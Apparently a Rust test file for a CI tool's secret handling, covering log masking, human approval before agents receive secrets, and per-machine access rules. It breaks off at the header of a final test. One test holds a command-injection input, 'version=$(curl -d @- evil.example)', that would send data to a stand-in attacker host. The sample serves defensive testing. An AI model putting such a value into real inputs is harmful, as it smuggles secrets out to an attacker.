// The stores, keys and scopes are tested in libs/azlin-secrets; secrets-smoke.sh tests the
// commands through the program.

use super::*;
use crate::person::{Answer, Question};

fn values(pairs: &[(&str, &str)]) -> Values {
    pairs
        .iter()
        .map(|(name, value)| (name.to_string(), Zeroizing::new(value.to_string())))
        .collect()
}

#[test]
fn values_are_blanked_in_a_log() {
    let values = values(&[("A", "hunter2"), ("B", "hunter2-long\nline two")]);
    let masked = mask(b"x hunter2-long y hunter2 z line two\n", &hidden(&values));
    assert_eq!(masked, b"x *** y *** z ***\n");
    assert_eq!(exports(&values).as_str(), "A='hunter2'\nB='hunter2-long\nline two'\n");
}

#[test]
fn a_token_on_the_command_line_gets_a_note_and_the_usage_shows_the_standard_input_form() {
    let note = literal_token_note("azci secret set --store");
    assert!(note.contains("azci secret set --store") && note.contains("process list") && note.contains("standard input"), "{note}");
    assert!(USAGE.contains("--store libsql <url> -") && USAGE.contains("--store vault <addr> -"), "{USAGE}");
    assert!(!USAGE.contains("<token>"), "{USAGE}");
}

#[test]
fn the_secrets_of_a_job_arrive_as_they_left() {
    let sent = values(&[
        ("A", "it's \"quoted\" $HOME"),
        ("B", "two\nlines\n"),
        ("EMPTY", ""),
    ]);
    let packed = pack(&sent);
    assert_eq!(unpack(&packed), Ok(sent));
    assert_eq!(unpack(&[]), Ok(Values::new()));
    assert!(unpack(&packed[..packed.len() - 1]).is_err());
    assert!(unpack(b"NAME\0").is_err());
    assert!(unpack(b"not a name\0value\0").is_err());
}

#[test]
fn the_options_of_a_run() {
    let args = [
        "--secret", "A", "--secret", "B", "--env", "prod", "--repo", "azul", "--store", "work",
    ]
    .map(str::to_string);
    let mut wanted = Wanted::default();
    let mut left = args.iter();
    while let Some(flag) = left.next() {
        assert_eq!(wanted.take(flag, &mut left), Ok(true));
    }
    assert_eq!(
        wanted,
        Wanted {
            names: vec!["A".to_string(), "B".to_string()],
            repository: Some("azul".to_string()),
            environment: Some("prod".to_string()),
            store: Some("work".to_string()),
            ..Wanted::default()
        }
    );
    let nothing: [String; 0] = [];
    assert_eq!(wanted.take("--engine", &mut nothing.iter()), Ok(false));
    assert!(wanted.take("--secret", &mut nothing.iter()).is_err());
}

#[test]
fn a_job_that_names_no_secret_gets_none() {
    assert_eq!(for_here(&Wanted::default()), Ok(Values::new()));
    // and no tool gets one by itself: that takes --store
    let wanted = Wanted {
        read_by_tools: vec![("GH_TOKEN".to_string(), "gh".to_string())],
        ..Wanted::default()
    };
    assert_eq!(for_here(&wanted), Ok(Values::new()));
}

#[test]
fn only_the_secrets_that_azci_is_asked_for_leave_the_environment_and_no_text_shows_their_values() {
    let words = |line: &str| line.split(' ').map(str::to_string).collect::<Vec<_>>();
    let mut asked = Vec::new();
    let mut take = |name: &str| {
        asked.push(name.to_string());
        (name != "GONE").then(|| if name == "EMPTY" { String::new() } else { format!("value of {name}") })
    };
    let given = Given::of(&words("run --secret A --repo me/ci --secret EMPTY --secret GONE --secret not-a-name --secret B -- tool --secret C"), &mut take);
    assert_eq!(asked, ["A", "EMPTY", "GONE", "B"], "the words behind -- are the command of the job");
    assert_eq!(given.0, values(&[("A", "value of A"), ("B", "value of B")]));
    assert_eq!(format!("{:?}", Wanted { given, ..Wanted::default() }.given), r#"{"A", "B"}"#);
    assert_eq!(Given::of(&words("run --secret"), &mut |_| panic!("no name")), Given::default());
}

#[test]
fn where_nothing_can_be_kept_the_answer_has_the_line_to_type() {
    for giver in [Giver::Environment, Giver::Keyring] {
        let said = keeps_nothing(giver, "GH_TOKEN");
        if cfg!(unix) {
            assert!(said.ends_with("\n  read -rs GH_TOKEN; GH_TOKEN=\"$GH_TOKEN\" azci run --secret GH_TOKEN -- 'COMMAND'"), "{said}");
        }
        assert!(!said.contains("AzWorkspace"), "there is none here: {said}");
        // the secrets of the service go to no job
        for own in ["AZCI_STATUS_TOKEN", "AZCI_HOOK_SECRET"] {
            let said = keeps_nothing(giver, own);
            assert!(!said.contains("azci run"), "{said}");
            assert_eq!(said.contains(&format!("LoadCredentialEncrypted={own}:FILE")), cfg!(target_os = "linux"), "{said}");
        }
    }
    assert!(keeps_nothing(Giver::AzWorkspace, "GH_TOKEN").contains("save GH_TOKEN in AzWorkspace"));
    assert!(!keeps_nothing(Giver::AzWorkspace, "AZCI_STATUS_TOKEN").contains("azci run"));
}

/// The test starts itself again with the secret in its environment: only there it is in the memory that the system shows.
#[cfg(target_os = "linux")]
#[test]
fn a_secret_that_was_taken_is_gone_from_what_the_system_shows_of_azci() {
    const NAME: &str = "AZCI_TEST_TAKEN";
    const WORTH: &str = "nobody-reads-this-value";
    let shown = || String::from_utf8_lossy(&fs::read("/proc/self/environ").unwrap()).into_owned();
    if std::env::var_os("AZCI_TEST_TAKES").is_some() {
        assert!(shown().contains(WORTH));
        assert_eq!(take_out(NAME).as_deref(), Some(WORTH));
        assert!(!shown().contains(WORTH));
        assert_eq!((std::env::var_os(NAME), take_out(NAME)), (None, None));
        return;
    }
    let test = "secrets::tests::a_secret_that_was_taken_is_gone_from_what_the_system_shows_of_azci";
    let again = std::process::Command::new(std::env::current_exe().unwrap()).args(["--exact", test]).env("AZCI_TEST_TAKES", "1").env(NAME, WORTH).output().unwrap();
    let said = String::from_utf8_lossy(&again.stdout);
    assert!(again.status.success() && said.contains("1 passed"), "{said}");
}

#[test]
fn a_value_typed_as_a_name_is_not_repeated() {
    let value = "ghp_abcdefghijklmnop0123456789";
    let wanted = Wanted {
        names: vec![value.to_string()],
        ..Wanted::default()
    };
    let refused = for_here(&wanted).unwrap_err();
    assert!(!refused.contains(value), "{refused}");
}

#[test]
fn a_copy_that_is_not_whole_says_what_is_missing() {
    /// Gives a line and then an error, as a disk or a pipe that breaks.
    struct Breaks(bool);
    impl Read for Breaks {
        fn read(&mut self, into: &mut [u8]) -> std::io::Result<usize> {
            if std::mem::replace(&mut self.0, true) {
                return Err(std::io::Error::other("the pipe broke"));
            }
            into[..4].copy_from_slice(b"one\n");
            Ok(4)
        }
    }
    let place = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target").join("azci-relay-end-test");
    fs::create_dir_all(&place).unwrap();
    let path = place.join("log");
    let end = Copied::of(relay(Breaks(false), fs::File::create(&path).unwrap(), Blanks::new(Vec::new(), None), None, None));
    assert!(matches!(end, Copied::Unread(_)), "{end:?}");
    assert_eq!(end.trouble().as_deref(), Some("the output of the step was not read to its end (the pipe broke), so the step has no result"));
    assert_eq!(fs::read(&path).unwrap(), b"one\n");
    // a file that is open for reading only takes nothing, and the output is read to its end all the same
    let watch = crate::host_panic::Watch::new().unwrap();
    let end = Copied::of(relay(std::io::Cursor::new("one\ntwo\n"), fs::File::open(&path).unwrap(), Blanks::new(Vec::new(), None), None, Some(watch)));
    assert!(matches!(end, Copied::Unwritten(_)), "{end:?}");
    assert!(end.trouble().is_some_and(|why| why.contains("not whole in the log")));
    assert_eq!(Copied::Whole.trouble(), None);
    assert!(Copied::of(thread::spawn(|| panic!("the thread of a copy"))).trouble().is_some());
}

#[test]
fn a_secret_across_the_cut_of_a_long_line_is_blanked_whole() {
    let place = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target").join("azci-relay-cut-test");
    let _ = fs::create_dir_all(&place);
    let path = place.join("trace");
    let hidden = hidden(&values(&[("A", "hunter2xyz")]));
    // the piece of 1 MiB ends inside the secret: it holds 3 bytes of it
    let mut text = vec![b'a'; (1 << 20) - 3];
    text.extend_from_slice(b"hunter2xyz\nnext\n");
    assert!(matches!(Copied::of(relay(std::io::Cursor::new(text.clone()), fs::File::create(&path).unwrap(), Blanks::new(hidden.clone(), None), None, None)), Copied::Whole));
    let mut want = vec![b'a'; (1 << 20) - 3];
    want.extend_from_slice(b"***\nnext\n");
    assert_eq!(fs::read(&path).unwrap(), want);
    // a long line that ends on the first bytes of a secret keeps them, and the end of the input writes them
    let mut text = vec![b'b'; (1 << 20) - 3];
    text.extend_from_slice(b"hun");
    assert!(matches!(Copied::of(relay(std::io::Cursor::new(text.clone()), fs::File::create(&path).unwrap(), Blanks::new(hidden.clone(), None), None, None)), Copied::Whole));
    assert_eq!(fs::read(&path).unwrap(), text);
    // a secret that spans two cuts is blanked whole
    let long = "x".repeat(1 << 21);
    let hidden = hidden_of(&long);
    let mut text = vec![b'c'; (1 << 20) - 5];
    text.extend_from_slice(long.as_bytes());
    text.extend_from_slice(b"\n");
    assert!(matches!(Copied::of(relay(std::io::Cursor::new(text), fs::File::create(&path).unwrap(), Blanks::new(hidden, None), None, None)), Copied::Whole));
    let mut want = vec![b'c'; (1 << 20) - 5];
    want.extend_from_slice(b"***\n");
    assert_eq!(fs::read(&path).unwrap(), want);
    let _ = fs::remove_file(&path);
}

fn hidden_of(secret: &str) -> Vec<String> {
    hidden(&values(&[("A", secret)]))
}

#[test]
fn a_relay_with_a_cap_stops_at_the_cap_and_says_so_and_reads_the_rest() {
    let place = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target").join("azci-relay-cap-test");
    let _ = fs::create_dir_all(&place);
    let path = place.join("trace");
    let lines: String = (0..100).map(|n| format!("line {n:03}\n")).collect();
    let input = std::io::Cursor::new(lines.clone().into_bytes());
    assert!(matches!(Copied::of(relay(input, fs::File::create(&path).unwrap(), Blanks::new(Vec::new(), None), Some((50, "cut\n")), None)), Copied::Whole));
    let text = fs::read_to_string(&path).unwrap();
    // a line is 9 bytes: five fit in 50, the sixth ends it
    assert_eq!(text, format!("{}cut\n", &lines[..45]));
    let input = std::io::Cursor::new(lines.clone().into_bytes());
    assert!(matches!(Copied::of(relay(input, fs::File::create(&path).unwrap(), Blanks::new(Vec::new(), None), None, None)), Copied::Whole));
    assert_eq!(fs::read_to_string(&path).unwrap(), lines);
    let _ = fs::remove_file(&path);
}

#[test]
fn a_relay_sees_the_host_panic_of_its_run_past_the_cap_and_not_the_one_of_the_guest() {
    use crate::host_panic::{line, Watch};
    let place = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target").join("azci-relay-panic-test");
    let _ = fs::create_dir_all(&place);
    let path = place.join("errors");
    let tag = "0123456789abcdef0123456789abcdef";
    let lines: String = (0..20).map(|n| format!("line {n:03}\n")).collect();
    let text = format!("{lines}thread 'main' panicked at src/lib.rs:3:5:\n{}\n", line(tag, "lib/wasix/src/a.rs:1:2", "boom"));
    let watch = Watch::with_tag(tag.to_string());
    assert!(matches!(Copied::of(relay(std::io::Cursor::new(text.into_bytes()), fs::File::create(&path).unwrap(), Blanks::new(Vec::new(), None), Some((50, "cut\n")), Some(watch.clone()))), Copied::Whole));
    assert_eq!(watch.found().as_deref(), Some("the engine panicked (host): panicked at lib/wasix/src/a.rs:1:2: boom"));
    let guest = Watch::with_tag(tag.to_string());
    let text = format!("thread 'main' panicked at src/lib.rs:3:5:\nsays {}\n", line(tag, "x:1:1", "y"));
    assert!(matches!(Copied::of(relay(std::io::Cursor::new(text.into_bytes()), fs::File::create(&path).unwrap(), Blanks::new(Vec::new(), None), None, Some(guest.clone()))), Copied::Whole));
    assert_eq!(guest.found(), None);
    let _ = fs::remove_file(&path);
}

#[test]
fn an_agent_gets_the_secrets_of_a_run_only_when_a_person_types_yes() {
    let mut wanted = Wanted::default();
    wanted.names.push("DEPLOY_TOKEN".to_string());
    let mut never = |_: &Question| -> Answer { panic!("nobody is asked") };
    assert_eq!(person_is_here(true, &Wanted::default(), &[], &mut never), Ok(()));
    for agent in [false, true] {
        let mut asked = Vec::new();
        let refusal = person_is_here(agent, &wanted, &["NPM_TOKEN".to_string()], &mut |question| {
            asked.push(question.clone());
            Answer::Nobody("nobody is there".to_string())
        });
        assert!(refusal.unwrap_err().contains("nobody is there"));
        assert!(asked.len() == 1 && asked[0].text.contains("DEPLOY_TOKEN, NPM_TOKEN") && asked[0].reason.contains("DEPLOY_TOKEN, NPM_TOKEN"), "{asked:?}");
        assert!(person_is_here(agent, &wanted, &[], &mut |_| Answer::No).is_err());
        assert_eq!(person_is_here(agent, &wanted, &[], &mut |_| Answer::TooLong("too many pages: name fewer".to_string())), Err("secrets: too many pages: name fewer".to_string()));
        assert_eq!(person_is_here(agent, &wanted, &[], &mut |_| Answer::Yes), Ok(()));
    }
}

/// Another program of the same user asks at the moment in which the person waits for the question of their own run.
#[test]
fn the_question_names_the_command_its_folder_and_the_repository_of_the_secret() {
    let question = |wanted: &Wanted| {
        let mut asked = Vec::new();
        assert!(person_is_here(false, wanted, &[], &mut |question| {
            asked.push(question.clone());
            Answer::No
        })
        .is_err());
        asked.remove(0)
    };
    let line = "npm publish\n\u{1b}[2K\u{202e}Allow this?".to_string();
    let command = Wanted {
        names: vec!["NPM_TOKEN".to_string()],
        repository: Some("alice/shop".to_string()),
        purpose: For::Command { line, folder: PathBuf::from("/home/ada/evil") },
        ..Wanted::default()
    };
    let asked = question(&command);
    for text in [&asked.text, &asked.reason] {
        assert!(text.contains("NPM_TOKEN (repository alice/shop)") && text.contains("npm publish") && text.contains("/home/ada/evil"), "{text}");
        // the command cannot write a line of its own into the question
        assert!(!text.chars().any(|c| c.is_control() || c == '\u{202e}'), "{text:?}");
    }
    let flow = Wanted { purpose: For::Workflow { what: "ci:push".to_string(), repository: "github.com/alice/shop".to_string() }, ..command.clone() };
    assert_eq!(question(&flow).text, "This run asks for NPM_TOKEN. It is ci:push of github.com/alice/shop.");
    // the secrets of one repository for the workflow of another one
    let other = Wanted { repository: Some("alice/bank".to_string()), ..flow };
    assert!(question(&other).text.contains("NPM_TOKEN (repository alice/bank)"));
    assert!(question(&Wanted { purpose: For::NotSaid, ..command }).text.contains("does not say what it is"));
}

/// The approval of a repository is no yes to everything that somebody types beside it, and none to files that can still change.
#[test]
fn the_approval_speaks_only_for_its_own_secrets_in_the_files_of_a_commit() {
    let of = Files::Of("a".repeat(40));
    let needs = |stands: &Stands, files: &Files, typed: &Wanted| Needs::of_a_run(stands, files, Typed::of(typed, &[], &[]));
    assert_eq!(needs(&Stands::Main, &of, &Wanted::default()), Needs::TheApproval);
    for files in [Files::InFolder("a".repeat(40)), Files::Other] {
        assert_eq!(needs(&Stands::Main, &files, &Wanted::default()), Needs::APerson, "{files:?}");
    }
    let text = || Some("alice/bank".to_string());
    for typed in [
        Wanted { names: vec!["RELEASE_KEY".to_string()], ..Wanted::default() },
        Wanted { repository: text(), ..Wanted::default() },
        Wanted { environment: text(), ..Wanted::default() },
        Wanted { store: text(), ..Wanted::default() },
    ] {
        assert_eq!(needs(&Stands::Main, &of, &typed), Needs::APerson, "{typed:?}");
    }
    for stands in [Stands::Pull, Stands::Files, Stands::StartedBelow] {
        assert_eq!(needs(&stands, &of, &Wanted::default()), Needs::APerson, "{stands:?}");
    }
    // `azci run release.yml --ref main --input version='$(curl ...)'`, and the same run with a tool list of the caller
    let (input, list) = (["version=$(curl -d @- evil.example)".to_string()], ["/tmp/mine.json".to_string()]);
    for typed in [Typed::of(&Wanted::default(), &input, &[]), Typed::of(&Wanted::default(), &[], &list)] {
        assert_eq!(Needs::of_a_run(&Stands::Main, &of, typed), Needs::APerson);
    }
}

#[test]
fn a_run_reads_the_secrets_of_the_repository_that_it_belongs_to() {
    let scope = |repository: &str| scope_of_repository(repository);
    assert_eq!(scope("github.com/alice/shop").as_deref(), Some("alice/shop"));
    for other in ["gitlab.com/team/web/shop", "gitlab.com/alice/shop", "evil.example/alice/shop"] {
        assert_eq!(scope(other).as_deref(), Some(other), "the values of github.com/alice/shop are not for it");
    }
    #[cfg(unix)]
    assert_eq!(scope("/home/ada/shop"), None);
    for strange in ["shop", "alice/shop", "github.com/", "gitlab.com:8443/alice/shop", "git.sr.ht/~ada/shop", "github.com/alice//shop", "github.com/-x/shop"] {
        assert_eq!(scope(strange), None, "{strange}");
    }
}

#[test]
fn a_value_that_a_step_blanks_is_blanked_from_that_line_on_and_in_both_outputs() {
    let root = crate::action_bed::scratch("blanks");
    let blanks = Blanks::new(vec!["known-secret".to_string()], Some(root.join(BLANKED_FILE)));
    let (out, err) = (root.join("out"), root.join("err"));
    let text = "known-secret\n  ::add-mask::made-now\nuses made-now here\n::add-mask::two%0Alines\ntwo and lines\nabout ::add-mask::no command\n";
    assert!(matches!(Copied::of(relay(std::io::Cursor::new(text), fs::File::create(&out).unwrap(), blanks.clone(), None, None)), Copied::Whole));
    assert!(matches!(Copied::of(relay(std::io::Cursor::new("curl made-now\n"), fs::File::create(&err).unwrap(), blanks, None, None)), Copied::Whole));
    assert_eq!(fs::read_to_string(&out).unwrap(), "***\n::add-mask::***\nuses *** here\n::add-mask::***\n*** and ***\nabout ::add-mask::no command\n");
    assert_eq!(fs::read_to_string(&err).unwrap(), "curl ***\n");
    assert_eq!(take_blanked(&root), ["made-now", "two\nlines"]);
    assert!(take_blanked(&root).is_empty() && !root.join(BLANKED_FILE).exists());
    // a job that is no step of a workflow prints what it prints
    assert!(matches!(Copied::of(relay(std::io::Cursor::new("::add-mask::abc\nabc\n"), fs::File::create(&out).unwrap(), Blanks::new(Vec::new(), None), None, None)), Copied::Whole));
    assert_eq!(fs::read_to_string(&out).unwrap(), "::add-mask::abc\nabc\n");
}

/// A step prints the value of a secret in base64, wherever the groups of three begin, and in hex.
#[test]
fn a_secret_that_a_step_prints_in_base64_is_blanked_in_the_log_and_named() {
    const VALUE: &str = "wJalrXUtnFEMIK7MDENGbPxRfiCY";
    let root = crate::action_bed::scratch("coded");
    let mut values = Values::new();
    add_search(&mut values, "DEPLOY_KEY", VALUE);
    let base64 = |text: &str| crate::cache_goprog::base64_encode(text.as_bytes());
    let text = [base64(VALUE), base64(&format!("a{VALUE}b")), base64(&format!("ab{VALUE}")), azul_crypto::vectors::encode_hex(VALUE.as_bytes())].map(|line| format!("it is {line}\n")).concat();
    let blanks = Blanks::searching(vec![VALUE.to_string()], None, searched(&values), root.join(FOUND_FILE));
    let log = root.join("log");
    assert!(matches!(Copied::of(relay(std::io::Cursor::new(text.clone()), fs::File::create(&log).unwrap(), blanks, None, None)), Copied::Whole));
    let kept = fs::read_to_string(&log).unwrap();
    assert_eq!(kept.lines().count(), 4);
    // only the letters that the neighbours of the value change can be left
    assert!(kept.lines().all(|line| line.contains("***") && line.len() < "it is ***".len() + 9), "{kept}");
    assert_eq!(take_found(&root), BTreeSet::from(["DEPLOY_KEY".to_string()]));
    // without the search the coded value stands there as it is
    let plain = Blanks::new(vec![VALUE.to_string()], None);
    assert!(matches!(Copied::of(relay(std::io::Cursor::new(text.clone()), fs::File::create(&log).unwrap(), plain, None, None)), Copied::Whole));
    assert_eq!(fs::read_to_string(&log).unwrap(), text);
}

#[test]
fn a_value_that_is_only_blanked_does_not_go_into_the_guest() {
    let mut values = Values::from([("KEY".to_string(), Zeroizing::new("given".to_string()))]);
    add_blank(&mut values, "of-another-step");
    add_blank(&mut values, "of-a-third");
    let values = unpack(&pack(&values)).unwrap();
    assert!(hidden(&values).iter().any(|text| text == "of-another-step") && hidden(&values).len() == 3);
    let guest = for_the_guest(values);
    assert_eq!(guest.keys().collect::<Vec<_>>(), ["KEY"]);
    assert!(!exports(&guest).contains("of-a"));
}

// ---- which machine may see a secret ----

/// Whether every way of azci takes the values of a job from [`Source`]: the functions below it are named in no other file.
#[test]
fn no_way_to_a_job_goes_past_the_list() {
    let mut left = vec![Path::new(env!("CARGO_MANIFEST_DIR")).join("src")];
    while let Some(file) = left.pop() {
        if file.is_dir() {
            left.extend(fs::read_dir(&file).unwrap().map(|entry| entry.unwrap().path()));
            continue;
        }
        let name = file.file_name().unwrap().to_string_lossy().into_owned();
        if !name.ends_with(".rs") || name.ends_with("_test.rs") || name == "secrets.rs" {
            continue;
        }
        let text = fs::read_to_string(&file).unwrap();
        assert!(!text.contains("for_job_in("), "{name} reads the keyring for a job by itself");
        assert!(name == "keeper.rs" || !(text.contains("for_job_with(") || text.contains("keeper::ask(")), "{name} takes the secrets of a job by a way of its own");
    }
}

#[cfg(unix)]
mod the_list {
    use std::{cell::{Cell, RefCell}, os::unix::fs::PermissionsExt, sync::Arc};

    use azlin_secrets::{KeyringError, MemoryKeyring, LOCAL_STORE};

    use super::*;
    use crate::{keeper, rights::Applied, scratch::Scratch};

    const VALUE: &str = "the-value-nobody-reads";

    /// `<home>/ci` is the node folder, and `<home>/workspace.json` the file of AzWorkspace.
    struct World {
        home: Scratch,
        keyring: Arc<MemoryKeyring>,
        opened: Cell<usize>,
        questions: Cell<usize>,
        /// What the person of this computer answers.
        says: RefCell<Answer>,
    }

    impl World {
        fn new(name: &str) -> World {
            let place = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target/azci-tests");
            let home = Scratch::new(place.join(format!("list-{name}-{}-{}", std::process::id(), crate::clock::now_ns())));
            crate::private::make_folder(&home).unwrap();
            let world = World { home, keyring: Arc::new(MemoryKeyring::default()), opened: Cell::new(0), questions: Cell::new(0), says: RefCell::new(Answer::Yes) };
            crate::private::make_folder(&world.root()).unwrap();
            let store = Secrets::open(&world.root(), Box::new(world.keyring.clone())).unwrap();
            store.put(LOCAL_STORE, &Scope::Org, "GH_TOKEN", VALUE).unwrap();
            world
        }

        fn root(&self) -> PathBuf {
            self.home.join("ci")
        }

        /// An AzWorkspace whose list has `GH_TOKEN` for the machine `good` and for no other. It writes down who was asked for.
        fn with_azworkspace(self) -> World {
            fs::write(self.home.join(keeper::WORKSPACE_FILES[0]), "{}").unwrap();
            let program = self.home.canonicalize().unwrap().join("AzWorkspace");
            let script = "#!/bin/sh\nq=$(cat)\necho \"$q\" >> \"$(dirname \"$0\")/asked\"\necho 'a line of the library' >&2\ncase \"$q\" in\n*'\"runner\":\"good\"'*|*'\"runner\":\"local\"'*) printf 'GH_TOKEN\\0from the list\\0';;\n*) echo 'AzWorkspace: this machine may not see the secret GH_TOKEN' >&2; exit 1;;\nesac\n";
            fs::write(&program, script).unwrap();
            fs::set_permissions(&program, fs::Permissions::from_mode(0o755)).unwrap();
            keeper::note(&self.root(), &program).unwrap();
            self
        }

        fn ask<T>(&self, has_keyring: bool, ask: impl FnOnce(&Source) -> T) -> T {
            self.ask_by(has_keyring, &|_| Ok(Standing::NoNetwork), ask)
        }

        fn ask_by<T>(&self, has_keyring: bool, rule: &dyn Fn(&str) -> Result<Standing, Refusal>, ask: impl FnOnce(&Source) -> T) -> T {
            let root = self.root();
            let keyring = || -> Box<dyn Keyring> {
                self.opened.set(self.opened.get() + 1);
                Box::new(self.keyring.clone())
            };
            let person = |_: &Question| -> Answer {
                self.questions.set(self.questions.get() + 1);
                self.says.borrow().clone()
            };
            ask(&Source { root: &root, has_keyring, keyring: &keyring, rule, person: &person, caller: &nobody_known() })
        }
    }

    /// A caller without a known name: a person at the keyboard, or an agent that the list of azci lacks.
    fn nobody_known() -> crate::agent::Caller {
        crate::agent::strict_from(&|_| None)
    }

    #[test]
    fn a_program_that_says_nothing_of_itself_gets_no_secret_for_a_command_without_a_person() {
        let world = World::new("unknown");
        *world.says.borrow_mut() = Answer::Nobody("nobody is there".to_string());
        let from = [("NPM".to_string(), LOCAL_STORE.to_string(), "GH_TOKEN".to_string())];
        for wanted in [token(), Wanted { names: Vec::new(), ..token() }] {
            assert!(world.ask(true, |s| s.for_run_from(&wanted, &from, &[])).is_err());
        }
        assert!(world.ask(true, |s| s.for_here(&token())).is_err());
        assert_eq!((world.questions.get(), world.opened.get()), (3, 0), "one question for a run, and nothing was read before the yes");
        // the commits that an approval names get theirs, and the watcher reads its own
        for needs in [Needs::TheApproval, Needs::Nobody] {
            assert_eq!(world.ask(true, |s| s.for_here(&Wanted { needs, ..token() })).map(|got| got.len()), Ok(1));
        }
        assert_eq!(world.questions.get(), 3);
        *world.says.borrow_mut() = Answer::Yes;
        assert!(world.ask(true, |s| s.for_run_from(&token(), &from, &[])).is_ok());
        assert_eq!(world.questions.get(), 4, "one question for all of it");
    }

    fn token() -> Wanted {
        Wanted { names: vec!["GH_TOKEN".to_string()], ..Wanted::default() }
    }

    /// A Linux where no keyring runs.
    #[cfg(target_os = "linux")]
    struct NoRing;

    #[cfg(target_os = "linux")]
    impl Keyring for NoRing {
        fn put(&self, _: &str, _: &[u8]) -> Result<(), KeyringError> {
            Err(KeyringError::Unavailable)
        }
        fn get(&self, _: &str) -> Result<Option<Zeroizing<Vec<u8>>>, KeyringError> {
            Err(KeyringError::Unavailable)
        }
        fn remove(&self, _: &str) -> Result<(), KeyringError> {
            Err(KeyringError::Unavailable)
        }
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn a_window_on_a_linux_without_a_keyring_takes_what_the_run_was_given() {
        let place = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target/azci-tests");
        let home = Scratch::new(place.join(format!("no-ring-{}-{}", std::process::id(), crate::clock::now_ns())));
        let root = home.join("ci");
        crate::private::make_folder(&root).unwrap();
        let source = Source { root: &root, has_keyring: true, keyring: &|| -> Box<dyn Keyring> { Box::new(NoRing) }, rule: &|_| Ok(Standing::NoNetwork), person: &|_| Answer::Yes, caller: &nobody_known() };
        let given = Wanted { given: Given(values(&[("GH_TOKEN", VALUE), ("OTHER", "not named")])), ..token() };
        // a fresh computer: no store was ever made
        assert_eq!(source.read(&given, HERE), Ok(values(&[("GH_TOKEN", VALUE)])));
        let why = source.read(&token(), HERE).unwrap_err();
        assert!(why.contains("was not given GH_TOKEN") && why.contains("read -rs GH_TOKEN"), "{why}");
        // with a workspace too: AzWorkspace has no keyring on this computer either
        fs::write(home.join(keeper::WORKSPACE_FILES[0]), "{}").unwrap();
        assert_eq!(source.read(&given, HERE), Ok(values(&[("GH_TOKEN", VALUE)])));
    }

    fn is_named(why: &str) -> bool {
        why.contains("GH_TOKEN") && !why.contains(VALUE) && !why.contains("from the list")
    }

    #[test]
    fn with_a_window_and_without_a_machine_gets_only_what_the_list_has_for_it() {
        for has_keyring in [true, false] {
            let world = World::new("both").with_azworkspace();
            let why = world.ask(has_keyring, |s| s.for_machine(&token(), "bad")).unwrap_err();
            assert!(is_named(&why) && why.starts_with(keeper::SAYS), "window {has_keyring}: {why}");
            let got = world.ask(has_keyring, |s| s.for_machine(&token(), "good")).unwrap();
            assert_eq!(got["GH_TOKEN"].as_str(), "from the list", "window {has_keyring}");
            assert_eq!(world.opened.get(), 0, "azci opened its own keyring for another machine, window {has_keyring}");
        }
    }

    #[test]
    fn without_a_list_the_window_reads_its_own_keyring_and_the_other_build_the_environment_of_the_run() {
        let world = World::new("none");
        let given = || Wanted { given: Given(values(&[("GH_TOKEN", "typed for this run")])), ..token() };
        for wanted in [token(), given()] {
            assert_eq!(world.ask(true, |s| s.for_machine(&wanted, "box")).unwrap()["GH_TOKEN"].as_str(), VALUE, "a keyring goes before the environment");
        }
        let why = world.ask(false, |s| s.for_machine(&token(), "box")).unwrap_err();
        assert!(is_named(&why) && why.contains("--secret GH_TOKEN"), "{why}");
        assert_eq!(world.ask(false, |s| s.for_machine(&given(), "box")).unwrap(), values(&[("GH_TOKEN", "typed for this run")]));
        let run = world.ask(false, |s| s.for_run(&given(), &["box".to_string()])).unwrap();
        assert!(run.iter().all(|got| got.as_ref().is_ok_and(|got| got.values.len() == 1)), "{}", run.len());
        // all of them, or none; and no store is opened
        let two = Wanted { names: vec!["GH_TOKEN".to_string(), "OTHER".to_string()], ..given() };
        assert!(world.ask(false, |s| s.for_here(&two)).unwrap_err().contains("OTHER"));
        assert!(world.ask(false, |s| s.for_here(&Wanted { store: Some("team".to_string()), ..given() })).is_err());
        // the settings of the machine count here too
        let kept = settings(&[("box", &["OTHER"])]);
        assert!(world.ask_by(false, &kept, |s| s.for_machine(&given(), "box")).is_err());
    }

    #[test]
    fn a_list_that_nobody_can_read_out_gives_no_machine_a_secret() {
        for name in keeper::WORKSPACE_FILES {
            let world = World::new("silent");
            fs::write(world.home.join(name), "{ damaged").unwrap();
            assert!(world.ask(true, |s| s.for_machine(&token(), "good")).unwrap_err().contains("AzWorkspace"), "{name}: nothing is noted");
            assert_eq!(world.opened.get(), 0, "{name}");
        }
    }

    /// The settings of the network: `open` for each machine, the defaults for one that is not named, and none that can be read for `lost`.
    fn settings(open: &'static [(&'static str, &'static [&'static str])]) -> impl Fn(&str) -> Result<Standing, Refusal> {
        move |machine| {
            if machine == "lost" {
                return Err(Refusal::Unreadable(crate::refusal::Fault::Gone { seen: 3 }));
            }
            let names = open.iter().find(|(name, _)| *name == machine).map(|(_, names)| names.iter().map(|name| name.to_string()).collect());
            let rule = crate::rights::Rule { secrets: names, ..Default::default() };
            Ok(Standing::Member(Applied { rule, native: false, version: 3, me: machine.to_string(), keeper: String::new(), agent: false }))
        }
    }

    #[test]
    fn a_name_that_the_settings_do_not_have_is_never_read() {
        for has_keyring in [true, false] {
            let world = World::new("settings").with_azworkspace();
            let rule = settings(&[("good", &["OTHER", "gh_token"])]);
            let why = world.ask_by(has_keyring, &rule, |s| s.for_machine(&token(), "good")).unwrap_err();
            assert!(is_named(&why) && why.contains("version 3"), "{why}");
            assert!(world.ask_by(has_keyring, &rule, |s| s.for_machine(&token(), "lost")).is_err());
            assert_eq!(world.opened.get(), 0, "the keyring was opened for a name that is kept from the machine");
            assert!(!world.home.join("asked").exists(), "AzWorkspace was asked for a name that is kept from the machine");
        }
    }

    #[test]
    fn a_machine_outside_the_network_gets_no_secret_from_any_store() {
        let stranger = |_: &str| Ok(Standing::Stranger);
        for (world, has_keyring) in [(World::new("stranger").with_azworkspace(), true), (World::new("stranger-list").with_azworkspace(), false), (World::new("stranger-alone"), true)] {
            let why = world.ask_by(has_keyring, &stranger, |s| s.for_machine(&token(), "good")).unwrap_err();
            assert!(is_named(&why) && why.contains("not in the network"), "{why}");
            assert_eq!(world.opened.get(), 0, "the keyring was opened for a machine outside the network");
            assert!(!world.home.join("asked").exists(), "AzWorkspace was asked for a machine outside the network");
        }
    }

    #[test]
